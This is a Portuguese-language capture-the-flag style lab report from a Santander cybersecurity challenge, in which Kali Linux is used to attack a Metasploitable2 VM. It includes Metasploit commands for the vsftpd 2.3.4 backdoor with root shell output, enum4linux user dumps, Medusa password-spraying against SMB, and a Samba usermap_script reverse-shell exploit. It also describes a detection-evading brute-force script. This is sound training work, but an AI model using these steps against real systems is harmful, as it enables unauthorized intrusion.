Desafio Santander
Cibersegurança 2025




Sumário
1.	Configuração do ambiente	2
2.	Informações do ambiente virtual	3
3.	Ataques simulados	3
3.1.	Enumeração	3
3.2.	Exploração de Vulnerabilidade do vsFTPd 2.3.4	4
3.2.1.	Exploração	4
3.2.2.	Conclusão da exploração do vsFTPd 2.3.4	6
3.3.	Força bruta em formulário web (DVWA)	7
3.3.1.	Executando o BHhttp.	7
3.3.2.	Conclusão da exploração Web	9
3.4.	Força bruta em serviço SMB (Samba)	9
3.4.1.	Enumeração ampla	9
3.4.2.	Ataque Password Spraying em SMB	14
3.4.3.	Iniciando o ataque	15
3.4.4.	Explorando o serviço smbd (SAMBA)	16
3.4.5.	Enumeração nas portas do SAMBA	16
3.4.6.	Tentativa de exploração	17
3.4.7.	O que é explorado	18
3.4.8.	Passos e resultado previsto	19
3.4.9.	Conclusão da exploração SAMBA	19
4.	Conclusão	20

1.	Configuração do ambiente
Kali Linux


Metasploitable2




2.	Informações do ambiente virtual
As máquinas foram configuradas no VMware Workstation, a placa de rede foi configurada em modo Bridged e as interfaces de rede nos Linux, foram configuradas com DHCP, devido a minha liberdade geográfica, os ips mudam frequentemente.

3.	Ataques simulados
3.1.	Enumeração
nmap
 
Identificada a versão do Apache em execução e que a porta 80 estava aberta.


Executada uma enumeração que confirmei a versão e me trouxe outras informações como a permissão de FTP anônimo, estabeleceu uma conexão de teste e validou a porta aberta e outras informações importantes, mas que nesse momento não seriam utilizadas.

Identifcado que há vulnerabilidades para a versão do vsftpd 2.3.4.

3.2.	 Exploração de Vulnerabilidade do vsFTPd 2.3.4
3.2.1.	Exploração 
Optei por utilizar o exploit “vsftpd 2.3.4 - Backdoor Command Execution (Metasploit)”

msfconsole


Realizada uma busca por vulnerabilidade no serviço vsftp da máquina Metasploitable2
msf > search vsFTPd
 
Uma vulnerabilidade dessa versão do vsFTPd é a possibilidade de acessarmos o serviço através de uma Backdoor.



Entendendo o processo:
msf > use exploit/unix/ftp/vsftpd_234_backdoor
Foi carregado o módulo de exploit para a backdoor conhecida do vsftpd 2.3.4.


[*] No payload configured, defaulting to cmd/unix/interact
Nenhum payload foi explicitamente definido; o Metasploit escolheu por padrão o cmd/unix/interact, ou seja, abrirá um shell de comando simples (não um meterpreter).

msf exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.31.166
RHOSTS => 192.168.31.166
msf exploit(unix/ftp/vsftpd_234_backdoor) > set RPORT 21
RPORT => 21
Configuramos o alvo (RHOSTS) e a porta do serviço FTP (RPORT=21).

msf exploit(unix/ftp/vsftpd_234_backdoor) > run
[*] 192.168.31.166:21 - The port used by the backdoor bind listener is already open
O exploit detectou que a porta usada pela backdoor no host alvo já está aberta, sinal claro de que o serviço vulnerável (vsftpd 2.3.4) contém a backdoor que cria um bind listener no host vítima.

id
[+] 192.168.31.166:21 - UID: uid=0(root) gid=0(root)

Ao obter shell, o comando id foi executado no alvo e retornou uid=0(root), você tem acesso root no sistema comprometido.

[*] Found shell.
[*] Command shell session 1 opened (192.168.31.178:39229 -> 192.168.31.166:6200) at 2025-10-22 08:09:14 -0400

Exploit bem-sucedido: uma sessão de shell (session 1) foi aberta. A notação 192.168.31.178:39229 -> 192.168.31.166:6200 mostra que seu host (192.168.31.178, porta 39229) está conectado à porta 6200 do alvo, essa é a porta onde a backdoor está escutando no host vítima.

3.2.2.	Conclusão da exploração do vsFTPd 2.3.4
O módulo explorou com sucesso a backdoor do vsftpd 2.3.4.
Foi aberto um shell remoto com privilégios root no alvo.

A backdoor criou um bind listener no lado da vítima (porta 6200 no exemplo) e o atacante conecta a ele.

Resultado: Acesso total no sistema (em laboratório, usar apenas para aprendizagem e documentação).

3.3.	Força bruta em formulário web (DVWA)
Durante a aula foram demonstradas algumas opções de ataque, entre elas o uso do Medusa. Optei por manter o DVWA em Security: High porque queria o desafio, e rapidamente encontrei limitações ao usar o Medusa. O ambiente redirecionava as conexões e o Medusa passou a gerar numerosos falsos positivos, tratando entradas inválidas como credenciais válidas. Diante dessa ineficácia, decidi adotar uma solução mais controlável e flexível que eu dominasse, implementei um shell script próprio para realizar os testes, o que me permitiu lidar melhor com os redirecionamentos, filtrar resultados e validar credenciais com mais precisão.

O Script BFhttp.sh quando executado solicita as informações do alvo, utilizei a técnica de e Password Spraying para dificultar que sistemas de detecção identificasse o ataque, caso encontre as credenciais de acesso, o ataque cessa e o script informa qual é o usuário e a senha que permitiram o acesso. (Testes realizados apenas em ambiente autorizado de laboratório.)

Nota 1:


3.3.1.	Executando o BHhttp.

Abaixo uma imagem parcial do Shell script criado para esse ataque.

O programa não apenas executa as tentativas de acesso, mas também gera logs detalhados voltados à auditoria para equipes de pentest. Implementa pausas controladas para evitar alto load na máquina alvo. Tentei incluir uma rotina para ajustar silenciosamente o nível de segurança do DVWA para Low, porém essa ação não funcionou neste caso e os testes foram conduzidos com Security: High.
Antes da execução, foi realizado um mapeamento minucioso do comportamento do site, validação de redirecionamentos, endpoints, cookies e fluxos de autenticação, e grande parte do sucesso dependeu de trabalho manual de enumeração e verificação. Em suma: o script automatizou e registrou as etapas, mas o reconhecimento prévio e a validação manual foram decisivos para o resultado.

O usuário e senha foram identificados, mas o Script não será amplamente divulgado, pois, sua execução não se restringe apenas há ambientes controlados, para profissionais de Red e Blue Teams que se interessarem, posso passar maiores informações e detalhes. Inclusive esse Script já tem uma versão em Python.




3.3.2.	Conclusão da exploração Web
A execução do ataque de força bruta ao formulário web do DVWA, mantido em modo Security: High, evidenciou os desafios impostos por mecanismos de segurança mais robustos — resultando em limitação e geração de falsos positivos ao usar o Medusa. A adoção de um script personalizado tornou possível contornar essas restrições, permitindo um tratamento mais eficiente dos redirecionamentos e validação precisa das credenciais. Toda a estratégia foi fundamentada em reconhecimento manual do ambiente, além da automação dos testes e do registro detalhado para auditoria. O sucesso na identificação das credenciais demonstra que, mesmo ambientes considerados “seguros”, ainda podem ser suscetíveis a técnicas persistentes e bem planejadas, reforçando a necessidade de defesa em profundidade e monitoramento contínuo mesmo em ambientes de laboratório.


3.4.	Força bruta em serviço SMB (Samba)
3.4.1.	Enumeração ampla

 

┌──(kali㉿kali)-[~]
└─$ enum4linux -a 192.168.15.108 | tee enum4_output.txt
Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Sun Nov  2 16:39:38 2025

 =========================================( Target Information )=========================================

Target ........... 192.168.15.108
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none


 ===========================( Enumerating Workgroup/Domain on 192.168.15.108 )===========================


[+] Got domain/workgroup name: WORKGROUP


 ===============================( Nbtstat Information for 192.168.15.108 )===============================

Looking up status of 192.168.15.108
        METASPLOITABLE  <00> -         B <ACTIVE>  Workstation Service
        METASPLOITABLE  <03> -         B <ACTIVE>  Messenger Service
        METASPLOITABLE  <20> -         B <ACTIVE>  File Server Service
        WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
        WORKGROUP       <1e> - <GROUP> B <ACTIVE>  Browser Service Elections

        MAC Address = 00-00-00-00-00-00

 ==================================( Session Check on 192.168.15.108 )==================================


[+] Server 192.168.15.108 allows sessions using username '', password ''


 ===============================( Getting domain SID for 192.168.15.108 )===============================

Domain Name: WORKGROUP
Domain Sid: (NULL SID)

[+] Can't determine if host is part of domain or part of a workgroup


 ==================================( OS information on 192.168.15.108 )==================================


[E] Can't get OS info with smbclient


[+] Got OS info for 192.168.15.108 from srvinfo:
        METASPLOITABLE Wk Sv PrQ Unx NT SNT metasploitable server (Samba 3.0.20-Debian)
        platform_id     :       500
        os version      :       4.9
        server type     :       0x9a03


 ======================================( Users on 192.168.15.108 )======================================

index: 0x1 RID: 0x3f2 acb: 0x00000011 Account: games    Name: games     Desc: (null)
index: 0x2 RID: 0x1f5 acb: 0x00000011 Account: nobody   Name: nobody    Desc: (null)
index: 0x3 RID: 0x4ba acb: 0x00000011 Account: bind     Name: (null)    Desc: (null)
index: 0x4 RID: 0x402 acb: 0x00000011 Account: proxy    Name: proxy     Desc: (null)
index: 0x5 RID: 0x4b4 acb: 0x00000011 Account: syslog   Name: (null)    Desc: (null)
index: 0x6 RID: 0xbba acb: 0x00000010 Account: user     Name: just a user,111,, Desc: (null)
index: 0x7 RID: 0x42a acb: 0x00000011 Account: www-data Name: www-data  Desc: (null)
index: 0x8 RID: 0x3e8 acb: 0x00000011 Account: root     Name: root      Desc: (null)
index: 0x9 RID: 0x3fa acb: 0x00000011 Account: news     Name: news      Desc: (null)
index: 0xa RID: 0x4c0 acb: 0x00000011 Account: postgres Name: PostgreSQL administrator,,,       Desc: (null)
index: 0xb RID: 0x3ec acb: 0x00000011 Account: bin      Name: bin       Desc: (null)
index: 0xc RID: 0x3f8 acb: 0x00000011 Account: mail     Name: mail      Desc: (null)
index: 0xd RID: 0x4c6 acb: 0x00000011 Account: distccd  Name: (null)    Desc: (null)
index: 0xe RID: 0x4ca acb: 0x00000011 Account: proftpd  Name: (null)    Desc: (null)
index: 0xf RID: 0x4b2 acb: 0x00000011 Account: dhcp     Name: (null)    Desc: (null)
index: 0x10 RID: 0x3ea acb: 0x00000011 Account: daemon  Name: daemon    Desc: (null)
index: 0x11 RID: 0x4b8 acb: 0x00000011 Account: sshd    Name: (null)    Desc: (null)
index: 0x12 RID: 0x3f4 acb: 0x00000011 Account: man     Name: man       Desc: (null)
index: 0x13 RID: 0x3f6 acb: 0x00000011 Account: lp      Name: lp        Desc: (null)
index: 0x14 RID: 0x4c2 acb: 0x00000011 Account: mysql   Name: MySQL Server,,,   Desc: (null)
index: 0x15 RID: 0x43a acb: 0x00000011 Account: gnats   Name: Gnats Bug-Reporting System (admin)        Desc: (null)
index: 0x16 RID: 0x4b0 acb: 0x00000011 Account: libuuid Name: (null)    Desc: (null)
index: 0x17 RID: 0x42c acb: 0x00000011 Account: backup  Name: backup    Desc: (null)
index: 0x18 RID: 0xbb8 acb: 0x00000010 Account: msfadmin        Name: msfadmin,,,       Desc: (null)
index: 0x19 RID: 0x4c8 acb: 0x00000011 Account: telnetd Name: (null)    Desc: (null)
index: 0x1a RID: 0x3ee acb: 0x00000011 Account: sys     Name: sys       Desc: (null)
index: 0x1b RID: 0x4b6 acb: 0x00000011 Account: klog    Name: (null)    Desc: (null)
index: 0x1c RID: 0x4bc acb: 0x00000011 Account: postfix Name: (null)    Desc: (null)
index: 0x1d RID: 0xbbc acb: 0x00000011 Account: service Name: ,,,       Desc: (null)
index: 0x1e RID: 0x434 acb: 0x00000011 Account: list    Name: Mailing List Manager      Desc: (null)
index: 0x1f RID: 0x436 acb: 0x00000011 Account: irc     Name: ircd      Desc: (null)
index: 0x20 RID: 0x4be acb: 0x00000011 Account: ftp     Name: (null)    Desc: (null)
index: 0x21 RID: 0x4c4 acb: 0x00000011 Account: tomcat55        Name: (null)    Desc: (null)
index: 0x22 RID: 0x3f0 acb: 0x00000011 Account: sync    Name: sync      Desc: (null)
index: 0x23 RID: 0x3fc acb: 0x00000011 Account: uucp    Name: uucp      Desc: (null)

user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]
user:[syslog] rid:[0x4b4]
user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]
user:[root] rid:[0x3e8]
user:[news] rid:[0x3fa]
user:[postgres] rid:[0x4c0]
user:[bin] rid:[0x3ec]
user:[mail] rid:[0x3f8]
user:[distccd] rid:[0x4c6]
user:[proftpd] rid:[0x4ca]
user:[dhcp] rid:[0x4b2]
user:[daemon] rid:[0x3ea]
user:[sshd] rid:[0x4b8]
user:[man] rid:[0x3f4]
user:[lp] rid:[0x3f6]
user:[mysql] rid:[0x4c2]
user:[gnats] rid:[0x43a]
user:[libuuid] rid:[0x4b0]
user:[backup] rid:[0x42c]
user:[msfadmin] rid:[0xbb8]
user:[telnetd] rid:[0x4c8]
user:[sys] rid:[0x3ee]
user:[klog] rid:[0x4b6]
user:[postfix] rid:[0x4bc]
user:[service] rid:[0xbbc]
user:[list] rid:[0x434]
user:[irc] rid:[0x436]
user:[ftp] rid:[0x4be]
user:[tomcat55] rid:[0x4c4]
user:[sync] rid:[0x3f0]
user:[uucp] rid:[0x3fc]

 ================================( Share Enumeration on 192.168.15.108 )================================


        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP

[+] Attempting to map shares on 192.168.15.108

//192.168.15.108/print$ Mapping: DENIED Listing: N/A Writing: N/A
//192.168.15.108/tmp    Mapping: OK Listing: OK Writing: N/A
//192.168.15.108/opt    Mapping: DENIED Listing: N/A Writing: N/A

[E] Can't understand response:

NT_STATUS_NETWORK_ACCESS_DENIED listing \*
//192.168.15.108/IPC$   Mapping: N/A Listing: N/A Writing: N/A
//192.168.15.108/ADMIN$ Mapping: DENIED Listing: N/A Writing: N/A

 ===========================( Password Policy Information for 192.168.15.108 )===========================

Password:


[+] Attaching to 192.168.15.108 using a NULL share

[+] Trying protocol 139/SMB...

[+] Found domain(s):

        [+] METASPLOITABLE
        [+] Builtin

[+] Password Info for Domain: METASPLOITABLE

        [+] Minimum password length: 5
        [+] Password history length: None
        [+] Maximum password age: Not Set
        [+] Password Complexity Flags: 000000

                [+] Domain Refuse Password Change: 0
                [+] Domain Password Store Cleartext: 0
                [+] Domain Password Lockout Admins: 0
                [+] Domain Password No Clear Change: 0
                [+] Domain Password No Anon Change: 0
                [+] Domain Password Complex: 0

        [+] Minimum password age: None
        [+] Reset Account Lockout Counter: 30 minutes
        [+] Locked Account Duration: 30 minutes
        [+] Account Lockout Threshold: None
        [+] Forced Log off Time: Not Set



[+] Retieved partial password policy with rpcclient:


Password Complexity: Disabled
Minimum Password Length: 0


 ======================================( Groups on 192.168.15.108 )======================================


[+] Getting builtin groups:


[+]  Getting builtin group memberships:


[+]  Getting local groups:


[+]  Getting local group memberships:


[+]  Getting domain groups:


[+]  Getting domain group memberships:


 =================( Users on 192.168.15.108 via RID cycling (RIDS: 500-550,1000-1050) )=================




[I] Found new SID:
S-1-5-21-1042354039-2475377354-766472396

[+] Enumerating users using SID S-1-5-21-1042354039-2475377354-766472396 and logon username '', password ''

S-1-5-21-1042354039-2475377354-766472396-500 METASPLOITABLE\Administrator (Local User)
S-1-5-21-1042354039-2475377354-766472396-501 METASPLOITABLE\nobody (Local User)
S-1-5-21-1042354039-2475377354-766472396-512 METASPLOITABLE\Domain Admins (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-513 METASPLOITABLE\Domain Users (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-514 METASPLOITABLE\Domain Guests (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1000 METASPLOITABLE\root (Local User)
S-1-5-21-1042354039-2475377354-766472396-1001 METASPLOITABLE\root (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1002 METASPLOITABLE\daemon (Local User)
S-1-5-21-1042354039-2475377354-766472396-1003 METASPLOITABLE\daemon (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1004 METASPLOITABLE\bin (Local User)
S-1-5-21-1042354039-2475377354-766472396-1005 METASPLOITABLE\bin (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1006 METASPLOITABLE\sys (Local User)
S-1-5-21-1042354039-2475377354-766472396-1007 METASPLOITABLE\sys (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1008 METASPLOITABLE\sync (Local User)
S-1-5-21-1042354039-2475377354-766472396-1009 METASPLOITABLE\adm (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1010 METASPLOITABLE\games (Local User)
S-1-5-21-1042354039-2475377354-766472396-1011 METASPLOITABLE\tty (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1012 METASPLOITABLE\man (Local User)
S-1-5-21-1042354039-2475377354-766472396-1013 METASPLOITABLE\disk (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1014 METASPLOITABLE\lp (Local User)
S-1-5-21-1042354039-2475377354-766472396-1015 METASPLOITABLE\lp (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1016 METASPLOITABLE\mail (Local User)
S-1-5-21-1042354039-2475377354-766472396-1017 METASPLOITABLE\mail (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1018 METASPLOITABLE\news (Local User)
S-1-5-21-1042354039-2475377354-766472396-1019 METASPLOITABLE\news (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1020 METASPLOITABLE\uucp (Local User)
S-1-5-21-1042354039-2475377354-766472396-1021 METASPLOITABLE\uucp (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1025 METASPLOITABLE\man (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1026 METASPLOITABLE\proxy (Local User)
S-1-5-21-1042354039-2475377354-766472396-1027 METASPLOITABLE\proxy (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1031 METASPLOITABLE\kmem (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1041 METASPLOITABLE\dialout (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1043 METASPLOITABLE\fax (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1045 METASPLOITABLE\voice (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1049 METASPLOITABLE\cdrom (Domain Group)

 ==============================( Getting printer info for 192.168.15.108 )==============================

No printers returned.


enum4linux complete on Sun Nov  2 16:39:43 2025


┌──(kali㉿kali)-[~]
└─$


3.4.2.	Ataque Password Spraying em SMB
Optei por utilizar a mesma técnica apresentada na aula, incluindo a utilização do software Medusa.

Gerando a lista de usuários
┌──(kali㉿kali)-[~]
└─$ echo -e "user\nmsfadmin\nservice" > smb_users.txt

┌──(kali㉿kali)-[~]
└─$ echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

┌──(kali㉿kali)-[~]
└─$ cat smb_users.txt

┌──(kali㉿kali)-[~]
└─$ cat senhas_spray.txt

 









3.4.3.	Iniciando o ataque

 

Explicação dos parâmetros
•	medusa: Executa o programa Medusa, ferramenta de força bruta para autenticação em serviços de rede.
•	-h 192.168.15.108: Define o IP do alvo onde será realizado o ataque (Metasploitable2).
•	-U smb_users.txt: Usa o arquivo smb_users.txt como lista de nomes de usuários que serão testados.
•	-P senhas_spray.txt: Usa o arquivo senhas_spray.txt como lista de senhas para testar os usuários.
•	-M smbnt: Indica que o módulo usado será smbnt, específico para autenticação SMB do Windows NT.
•	-t 2: Determina que serão utilizados 2 threads por alvo, ou seja, duas tentativas simultâneas por usuário.
•	-T 50: Define 50 conexões paralelas no total, acelerando o processo de teste.












3.4.4.	Explorando o serviço smbd (SAMBA)

Listando os diretórios compartilhados através do SAMBA.


3.4.5.	Enumeração nas portas do SAMBA
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian (workgroup: WORKGROUP)


Para identificar vulnerabilidades específicas do Samba no Metasploitable2 usando o Kali Linux, especialmente nas portas 139/tcp e 445/tcp, o recomendado é rodar o Nmap com scripts voltados para SMB/Samba:

nmap -p 139,445 --script=smb-vuln* 192.168.15.108


Este script verifica se o alvo está vulnerável a execução remota de código via upload de biblioteca em share gravável.
nmap -p 445 --script=smb-vuln-cve-2017-7494 192.168.15.108

Os testes não foram conclusivos, então decidi testar a exploração.




3.4.6.	Tentativa de exploração 
Esses comandos do Metasploit têm como objetivo explorar uma vulnerabilidade conhecida no Samba, especificamente a CVE-2007-2447, presente em versões 3.0.20 até 3.0.25rc3, bastante típica do Metasploitable2.

msfconsole







 


Esses comandos do Metasploit têm como objetivo explorar uma vulnerabilidade conhecida no Samba, especificamente a CVE-2007-2447, presente em versões 3.0.20 até 3.0.25rc3, bastante típica do Metasploitable2.

3.4.7.	O que é explorado
•	Vulnerabilidade “username map script”: Essa falha está relacionada ao mau uso da configuração “username map script” no Samba. Ao enviar um nome de usuário especialmente construído (com metacaracteres do Shell), é possível fazer com que o Samba execute comandos arbitrários no sistema do alvo, mesmo sem autenticação prévia.
•	Impacto: Um invasor pode obter execução remota de comandos como root, abrindo um shell reverso no sistema comprometido. O payload cmd/unix/reverse serve para que o alvo se conecte de volta ao seu Kali, permitindo que execute comandos no sistema vulnerável.

3.4.8.	Passos e resultado previsto
•	O comando use exploit/multi/samba/usermap_script seleciona o exploit específico para essa vulnerabilidade.
•	set RHOSTS 192.168.15.108 define o alvo (Metasploitable2).
•	set PAYLOAD cmd/unix/reverse escolhe um payload para shell reverso.
•	set LHOST <seu_IP> configura o IP do seu Kali, para receber o shell.
•	run executa o ataque. Se o alvo for vulnerável, você ganha acesso remoto via shell, geralmente com privilégios elevados.







3.4.9.	Conclusão da exploração SAMBA
A análise do Samba no Metasploitable2 evidenciou que, mesmo sem vulnerabilidades detectadas pelos scans automáticos do Nmap, foi possível explorar a falha CVE-2007-2447 usando o Metasploit. O exploit permitiu acesso remoto ao sistema alvo com privilégios elevados, reforçando a importância de combinar varreduras com testes práticos ao avaliar a segurança de ambientes legados em laboratórios.

4.	Conclusão
Conforme estabelecido no desafio, foram conduzidos ataques de força bruta contra os serviços FTP, Web e SMB utilizando um ambiente virtualizado composto por Kali Linux e Metasploitable2 no VMware Workstation. Todas as atividades foram realizadas em ambiente controlado, exclusivamente para fins didáticos. Ferramentas como Medusa, Nmap, msfconsole e scripts personalizados permitiram não apenas atender aos requisitos mínimos do desafio, mas também ir além na identificação de vulnerabilidades adicionais. Esse processo demonstrou que, com análise criteriosa, é possível identificar brechas que poderiam ser mitigadas preventivamente. Os resultados reforçam a importância fundamental de práticas contínuas de segurança em organizações públicas e privadas, pois mesmo métodos de varredura considerados simples podem revelar pontos críticos de vulnerabilidade, muitas vezes ignorados, mas que facilitam ataques reais caso não sejam tratados adequadamente.





